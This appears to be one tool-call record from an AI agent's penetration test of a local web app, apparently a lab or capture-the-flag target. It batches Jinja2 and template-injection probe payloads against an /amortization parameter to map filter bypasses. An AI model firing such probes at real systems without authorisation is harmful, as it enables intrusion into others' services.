# Action Call Record

## Action

- Name: tool_compose
- Human Readable Thought: 并行测试/amortization term参数各字符过滤边界

## Params

```json
{"@action":"tool_compose","human_readable_thought":"并行测试/amortization term参数各字符过滤边界","identifier":"amortization_filter_char_test","next_movements":[{"content":"通过/amortization参数过滤绕过确认Jinja2引擎并建立侧信道","id":"confirm_jinja2_via_amortization","op":"add"}],"tool_compose_payload":"[{\"call_id\":\"baseline_term60\",\"tool_name\":\"do_http_request\",\"call_intent\":\"GET /amortization?term=60 正常数字基线，确认响应体结构与长度\",\"params\":{\"url\":\"http://127.0.0.1:32793/amortization\",\"query-params\":\"term=60\",\"headers\":\"Cookie: session=eyJ1c2VyX2lkIjoxfQ.apTdPQ.pcqXVadE7yNZnhKD_PemOcW-fEA\",\"redirect-times\":0,\"show-request\":\"yes\",\"timeout\":10}},{\"call_id\":\"test_jinja2_block\",\"tool_name\":\"do_http_request\",\"call_intent\":\"GET /amortization?term={%if 1==1%}A{%endif%} 测试Jinja2块语法{%是否被过滤\",\"params\":{\"url\":\"http://127.0.0.1:32793/amortization\",\"query-params\":\"term={%if 1==1%}A{%endif%}\",\"headers\":\"Cookie: session=eyJ1c2VyX2lkIjoxfQ.apTdPQ.pcqXVadE7yNZnhKD_PemOcW-fEA\",\"redirect-times\":0,\"show-request\":\"yes\",\"timeout\":10}},{\"call_id\":\"test_dollar_brace\",\"tool_name\":\"do_http_request\",\"call_intent\":\"GET /amortization?term=${7*7} 测试${是否被过滤\",\"params\":{\"url\":\"http://127.0.0.1:32793/amortization\",\"query-params\":\"term=${7*7}\",\"headers\":\"Cookie: session=eyJ1c2VyX2lkIjoxfQ.apTdPQ.pcqXVadE7yNZnhKD_PemOcW-fEA\",\"redirect-times\":0,\"show-request\":\"yes\",\"timeout\":10}},{\"call_id\":\"test_single_brace\",\"tool_name\":\"do_http_request\",\"call_intent\":\"GET /amortization?term={7} 测试单花括号是否被过滤\",\"params\":{\"url\":\"http://127.0.0.1:32793/amortization\",\"query-params\":\"term={7}\",\"headers\":\"Cookie: session=eyJ1c2VyX2lkIjoxfQ.apTdPQ.pcqXVadE7yNZnhKD_PemOcW-fEA\",\"redirect-times\":0,\"show-request\":\"yes\",\"timeout\":10}},{\"call_id\":\"test_star_only\",\"tool_name\":\"do_http_request\",\"call_intent\":\"GET /amortization?term=7*7 测试星号是否被过滤\",\"params\":{\"url\":\"http://127.0.0.1:32793/amortization\",\"query-params\":\"term=7*7\",\"headers\":\"Cookie: session=eyJ1c2VyX2lkIjoxfQ.apTdPQ.pcqXVadE7yNZnhKD_PemOcW-fEA\",\"redirect-times\":0,\"show-request\":\"yes\",\"timeout\":10}}]"}
```

